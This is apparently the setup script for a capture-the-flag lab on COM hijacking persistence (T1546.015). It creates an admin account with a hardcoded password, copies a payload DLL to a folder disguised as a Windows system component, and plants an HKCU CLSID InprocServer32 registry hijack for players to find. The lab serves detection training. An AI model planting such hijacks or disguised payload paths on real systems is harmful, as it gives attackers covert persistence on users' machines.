# T1546.015 – COM Hijacking Persistence | Challenge Setup
#Requires -RunAsAdministrator
$ErrorActionPreference = 'Stop'
$PlayerUsr = "player"
$PlayerPwd = ConvertTo-SecureString "Player@123!" -AsPlainText -Force
$FlagPath  = "C:\Windows\System32\flag_T1546_015.txt"
$Flag      = "HACKTIFY{COM_HIJACKING_PERSISTENCE_$($env:COMPUTERNAME)}"

if (-not (Get-LocalUser -Name $PlayerUsr -ErrorAction SilentlyContinue)) {
    New-LocalUser -Name $PlayerUsr -Password $PlayerPwd -FullName "Challenge Player" -PasswordNeverExpires
    Add-LocalGroupMember -Group "Administrators" -Member $PlayerUsr
}

# CLSID target: {BCDE0395-E52F-467C-8E3D-C4579291692E} (MMDeviceEnumerator - commonly used)
$CLSID = "{BCDE0395-E52F-467C-8E3D-C4579291692E}"
$HijackPath = "HKCU:\SOFTWARE\Classes\CLSID\$CLSID\InprocServer32"

# Check if payload DLL exists
$ScriptDir = Split-Path -Parent $MyInvocation.MyCommand.Path
$DllSrc = Join-Path $ScriptDir "com_payload.dll"
$DllDest = "C:\ProgramData\Microsoft\Windows\SystemComponents\com_payload.dll"
New-Item -ItemType Directory -Path (Split-Path $DllDest) -Force | Out-Null

if (Test-Path $DllSrc) {
    Copy-Item $DllSrc $DllDest -Force
    $DllPath = $DllDest
} else {
    # BAT wrapper for simulation
    '@echo off' + "`r`ntype C:\Windows\System32\flag_T1546_015.txt > C:\Users\Public\flag.txt 2>nul" | Set-Content "$env:TEMP\com_sim.bat"
    $DllPath = $DllDest  # registry points here for detection training
    Write-Warning "com_payload.dll not found - registry planted for detection training"
}

# Plant HKCU COM hijack (no admin needed for HKCU - shows why this is dangerous)
New-Item -Path $HijackPath -Force | Out-Null
New-ItemProperty -Path $HijackPath -Name "(Default)" -Value $DllPath -PropertyType String -Force | Out-Null
New-ItemProperty -Path $HijackPath -Name "ThreadingModel" -Value "Apartment" -PropertyType String -Force | Out-Null
Write-Host "[+] COM hijack planted: HKCU\SOFTWARE\Classes\CLSID\$CLSID"

Set-Content -Path $FlagPath -Value $Flag
$acl = Get-Acl $FlagPath; $acl.SetAccessRuleProtection($true,$false)
$acl.AddAccessRule((New-Object System.Security.AccessControl.FileSystemAccessRule("Administrators","FullControl","Allow")))
Set-Acl -Path $FlagPath -AclObject $acl

Set-Content "C:\Users\Public\Desktop\README.txt" "=== T1546.015 COM Hijacking ===`r`nLogin: $PlayerUsr / Player@123!`r`nFind COM hijack: HKCU\SOFTWARE\Classes\CLSID\`r`nCompare HKCU vs HKLM CLSID entries. Discrepancies = hijacks.`r`nTarget CLSID: $CLSID`r`nFlag: $FlagPath"
Write-Host "[+] T1546.015 setup complete."
